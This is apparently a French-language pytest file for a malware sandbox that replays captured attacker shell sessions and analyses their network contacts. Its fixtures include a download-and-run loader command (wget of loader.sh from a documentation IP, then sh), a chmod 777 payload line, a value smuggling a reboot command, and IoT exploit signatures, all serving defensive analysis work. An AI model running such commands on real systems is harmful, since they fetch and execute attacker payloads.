# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.

# Rejeu d'une session, catalogue, contacts du pcap, sortie de la charge (#4574) : aucun accès système réel.
import json
import struct
import subprocess
import sys
from pathlib import Path

import pytest

PKG = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(PKG))
sys.path.insert(0, str(Path(__file__).parent))
from sas_banc import passage, rejeu  # noqa: E402
from sas_banc.contacts import contacts_pcap  # noqa: E402
from test_passage import banc  # noqa: E402,F401 — fixture partagée

PIEGE = "echo 'it'\"'\"'s' ; sh loader.sh"
SESSION = [
    {"type": "debut", "session": "20261208T052554Z-f6143a37c8cd", "decor": "m68k", "t": "2026-12-08T05:25:54Z"},
    {"type": "login", "utilisateur": "admin"},
    {"type": "commande", "commande": "cd /tmp; wget http://198.51.100.7/loader.sh", "t": "2026-12-08T05:26:04Z"},
    {"type": "commande", "commande": PIEGE, "t": "2026-12-08T05:26:09Z"},
    {"type": "commande", "commande": "   "},
]


def _session(tmp_path):
    f = tmp_path / "s.jsonl"
    f.write_text("\n".join(json.dumps(x) for x in SESSION) + "\nillisible\n")
    return f


def test_script_rejeu_etape_par_etape(tmp_path):
    info = rejeu.lire_session(_session(tmp_path))
    assert [c["n"] for c in info["commandes"]] == [1, 2] and info["decor"] == "m68k"
    s = rejeu.script(info).decode()
    assert s.startswith("#!/bin/sh\n")
    assert "eval " + rejeu._quote(PIEGE) + ' > "$R/2.out" 2>&1' in s
    # la quotation rend la commande intacte, sans jamais l'exécuter (printf seulement)
    p = subprocess.run(["sh", "-c", "printf %s " + rejeu._quote(PIEGE)], capture_output=True, text=True)
    assert p.stdout == PIEGE
    assert subprocess.run(["sh", "-n", "-c", s]).returncode == 0
    vide = tmp_path / "v.jsonl"
    vide.write_text(json.dumps(SESSION[0]) + "\n")
    with pytest.raises(rejeu.SessionInvalide):
        rejeu.lire_session(vide)


def test_scenario_chronologie_et_flux(tmp_path):
    info = rejeu.lire_session(_session(tmp_path))
    sorties = {"journal": b"1 debut 100.0\n1 fin 0 102.0\n2 debut 103.0\n", "1.out": b"ok\n"}
    repere = (1796717700.0, 100.0)  # uptime 100 = 2026-12-08T08:15:00Z
    flux = [{"t": "2026-12-08T08:15:01Z", "proto": "http", "dest": "198.51.100.7/loader.sh"},
            {"t": "2026-12-08T08:20:00Z", "proto": "dns", "dest": "loin"}]
    sc = rejeu.scenario(info, sorties, flux, repere)
    e1, e2 = sc["etapes"]
    assert e1["jouee"] and e1["code"] == 0 and e1["sortie"] == "ok\n" and e1["debut"].startswith("2026-12-08T08:15:00")
    assert [f["dest"] for f in e1["flux"]] == ["198.51.100.7/loader.sh"]
    assert e2["jouee"] and e2["code"] is None and e2["fin"] is None
    assert sc["interrompu_a"] is None and sc["format"] == "secubox-sas-banc/scenario/1"


def _pcap(paquets):
    h = struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1)
    for i, (src, dst, proto, dport, flags) in enumerate(paquets):
        ip = bytearray(20)
        ip[0], ip[9] = 0x45, proto
        ip[2:4] = struct.pack(">H", 40)
        ip[12:16], ip[16:20] = bytes(map(int, src.split("."))), bytes(map(int, dst.split(".")))
        l4 = bytearray(20)
        l4[2:4] = struct.pack(">H", dport)
        l4[13] = flags
        trame = b"\x00" * 12 + b"\x08\x00" + bytes(ip) + bytes(l4)
        h += struct.pack("<IIII", 1796717700 + i, 0, len(trame), len(trame)) + trame
    return h


def test_contacts_pcap_destinations_d_origine(tmp_path):
    f = tmp_path / "flux.pcap"
    f.write_bytes(_pcap([("10.101.0.2", "203.0.113.9", 6, 23, 0x02), ("10.101.0.2", "203.0.113.9", 6, 23, 0x10),
                         ("10.101.0.2", "198.51.100.1", 17, 6881, 0), ("10.101.0.1", "10.101.0.2", 17, 53, 0)]))
    c = contacts_pcap(f)
    assert [(x["proto"], x["dest"], x["port"], x["paquets"], x["syn"]) for x in c] == [
        ("tcp", "203.0.113.9", 23, 2, 1), ("udp", "198.51.100.1", 6881, 1, 0)]
    assert contacts_pcap(tmp_path / "absent") == []


def test_rejeu_complet_catalogue_et_sortie(banc, tmp_path):  # noqa: F811
    cat = tmp_path / "cat"
    cat.mkdir()
    (cat / "bot.m68k").write_bytes(b"BOT")
    (cat / "lien").symlink_to("/etc/passwd")
    (cat / "mauvais nom").write_bytes(b"x")
    d = passage.passer(None, 90, banc.c, catalogue=cat, session=_session(tmp_path))
    r = json.loads((d / "rapport.json").read_text())
    assert r["arch"] == "sh" and r["erreur"] is None
    assert [x["nom"] for x in r["catalogue"]] == ["bot.m68k"] and (d / "catalogue/bot.m68k").read_bytes() == b"BOT"
    assert r["rejeu"]["session"] == "20261208T052554Z-f6143a37c8cd" and r["rejeu"]["etapes"] == 2
    assert r["sortie"]["apercu"] == "bot en ligne\n" and (d / "sortie.txt").read_text() == "bot en ligne\n"
    sc = json.loads((d / "scenario.json").read_text())
    assert sc["etapes"][0]["sortie"] == "Connecting to 1.2.3.4\n" and sc["etapes"][1]["code"] is None
    assert r["contacts"] == [] and r["c2"] == []
    # depart.json (page du banc, 0.7.0) : ce que l'API sert pendant le passage, commandes prévues comprises.
    dep = json.loads((d / "depart.json").read_text())
    assert dep["id"] == r["id"] and dep["debut"] == r["debut"] and dep["duree"] == 90 and dep["type"] == "session"
    assert len(dep["commandes"]) == 2 and oct((d / "depart.json").stat().st_mode & 0o777) == "0o640"
    assert passage.main(["--session", str(_session(tmp_path)), str(_session(tmp_path))]) == 2


def test_fichier_cache_garde_son_point():
    import io
    import tarfile
    from sas_banc.diff import tmpfs_depuis_tar
    b = io.BytesIO()
    with tarfile.open(fileobj=b, mode="w") as tar:
        for n in ("./.i", "./x/.y"):
            ti = tarfile.TarInfo(n)
            ti.size = 1
            tar.addfile(ti, io.BytesIO(b"z"))
    b.seek(0)
    assert sorted(x["chemin"] for x in tmpfs_depuis_tar(b)) == ["/tmp/.i", "/tmp/x/.y"]


def test_strace_separee_de_la_sortie():
    txt = "5 openat(AT_FDCWD,\"/x\",O_RDONLY) = 3\nConnecting to h\n = 0\n5 --- SIGCHLD ---\nok\n"
    assert rejeu.separer_strace(txt) == ("Connecting to h\nok\n", 3)


def test_rejeu_sous_le_nom_sh():
    ctl = (PKG / "sbin/secubox-sas-bancctl").read_text()
    assert 'attacher "$1" "$qui" /bin/busybox sh -c "$DANS_TMP" "/usr/lib/banc/$h/sh" -strace $TRACE_ENFANTS /bin/busybox sh /tmp/banc/x' in ctl
    assert 'ln -sfn "/usr/bin/qemu-$a-static" "$ROOTFS/usr/lib/banc/$a/sh"' in (PKG / "sbin/secubox-sas-banc-prep").read_text()


def test_strace_signal_sans_pid_filtre():
    txt = "--- SIGCHLD {si_signo=SIGCHLD, si_code=1, si_pid=31} ---\nok\n+++ exited with 0 +++\n"
    assert rejeu.separer_strace(txt) == ("ok\n", 2)


def test_catalogue_nom_entier_seulement():
    from sas_banc.file import _nomme
    assert _nomme("i", "wget http://h:1/i; chmod 777 i")
    assert _nomme(".i", "wget http://h:1/.i")
    assert not _nomme("i", "enable; config terminal; linuxshell")
    assert not _nomme("i", "wget http://h/.i")
    assert not _nomme("bot.arm", "wget http://h/bot.arm7")


# #4574 (terrain 08/12) : tous les contacts regroupés par (proto, port), au-delà du plafond de la liste.
def test_contacts_groupes_sans_plafond(tmp_path, monkeypatch):
    from sas_banc import contacts as ct
    monkeypatch.setattr(ct, "CONTACTS_MAX", 3)
    paquets = [("10.101.0.2", f"203.0.113.{i}", 6, 37215, 0x02) for i in range(1, 9)]
    paquets += [("10.101.0.2", "203.0.113.1", 6, 37215, 0x10), ("10.101.0.2", "198.51.100.1", 17, 6881, 0)]
    f = tmp_path / "flux.pcap"
    f.write_bytes(_pcap(paquets))
    r = ct.analyser_pcap(f)
    assert len(r["contacts"]) == 3 and r["contacts_total"] == 9 and r["pcap_tronque"] is False
    g = r["contacts_groupes"]
    assert [(x["proto"], x["port"], x["destinations"], x["paquets"], x["syn"]) for x in g] == [
        ("tcp", 37215, 8, 9, 8), ("udp", 6881, 1, 1, 0)]
    assert len(g[0]["exemples"]) == 5 and g[0]["premier"] <= g[0]["dernier"]


def test_c2_groupes_relus_et_signature_sans_ip(tmp_path):
    from sas_banc.contacts import lire_c2_groupes
    (tmp_path / "c2_groupes.json").write_text(json.dumps({"format": "secubox-sas-banc/c2-groupes/1", "total": 4321,
        "groupes": [{"proto": "tcp", "port": 52869, "signature": "POST /picdesc.xml Host: 203.0.113.9:52869\x01",
                     "flux": 4000, "octets": 9, "destinations": 2, "exemples": ["203.0.113.9"]},
                    {"proto": "icmp", "port": 0, "signature": "x", "flux": 1},
                    {"proto": "tcp", "port": 7574, "signature": "GET /x 198.51.100.4", "flux": 321}]}))
    g, total = lire_c2_groupes(tmp_path)
    assert total == 4321 and [x["port"] for x in g] == [52869, 7574]
    assert g[0]["signature"] == "POST /picdesc.xml Host: <hote>" and g[1]["signature"] == "GET /x <ip>"
    assert lire_c2_groupes(tmp_path / "absent") == ([], None)


# #4574 : `uname -m` du rejeu annonce la machine du décor de la session, pas celle de l'hôte.
@pytest.mark.skipif(not Path("/usr/bin/busybox").exists() and not Path("/bin/busybox").exists(),
                    reason="busybox absent")
def test_rejeu_uname_du_decor(tmp_path):
    bb = "/usr/bin/busybox" if Path("/usr/bin/busybox").exists() else "/bin/busybox"
    info = {"session": "s", "decor": "m68k", "commandes": [{"n": 1, "commande": "uname -m"},
                                                          {"n": 2, "commande": "echo $(uname -a)"}]}
    x = tmp_path / "x.sh"
    x.write_bytes(rejeu.script(info, rep=str(tmp_path / "r")))
    subprocess.run([bb, "sh", str(x)], check=True, timeout=30)
    assert (tmp_path / "r" / "1.out").read_text() == "m68k\n"
    hote = subprocess.run([bb, "uname", "-m"], capture_output=True, text=True).stdout.strip()
    assert hote not in (tmp_path / "r" / "2.out").read_text() and "m68k" in (tmp_path / "r" / "2.out").read_text()
    # Décor inconnu ou forgé : aucune fonction, aucun texte de la session dans le script.
    forge = rejeu.script({"decor": "m68k'; reboot; '", "commandes": [{"n": 1, "commande": "true"}]}).decode()
    assert "uname()" not in forge and "reboot" not in forge


def test_echantillon_demarre_dans_tmp():
    """#4574 : depuis / (non inscriptible), un chargeur ne pouvait pas enregistrer le robot téléchargé."""
    ctl = (Path(__file__).resolve().parents[1] / "sbin" / "secubox-sas-bancctl").read_text()
    assert "DANS_TMP='cd /tmp || exit 1; exec \"$0\" \"$@\"'" in ctl
    assert ctl.count('-c "$DANS_TMP"') == 4  # 0.11.3 : relance avec ou sans argument


def test_redirection_ratee_ne_tue_pas_le_rejeu(tmp_path):
    """Une redirection ratée sur une primitive spéciale (« : > /absent/x ») ne doit pas arrêter le rejeu (#4574)."""
    import shutil
    import subprocess
    import pytest
    sh = shutil.which("busybox") or shutil.which("dash")
    if not sh:
        pytest.skip("ni busybox ni dash")
    from sas_banc import rejeu
    info = {"session": "t", "commandes": [{"n": 1, "commande": ": > /absent-4574/x"}, {"n": 2, "commande": "echo vivant"}]}
    f = tmp_path / "r.sh"
    f.write_bytes(rejeu.script(info, rep=str(tmp_path / "R")))
    args = [sh, "sh", str(f)] if sh.endswith("busybox") else [sh, str(f)]
    subprocess.run(args, timeout=30, check=False)
    assert (tmp_path / "R" / "2.out").read_text().strip() == "vivant"
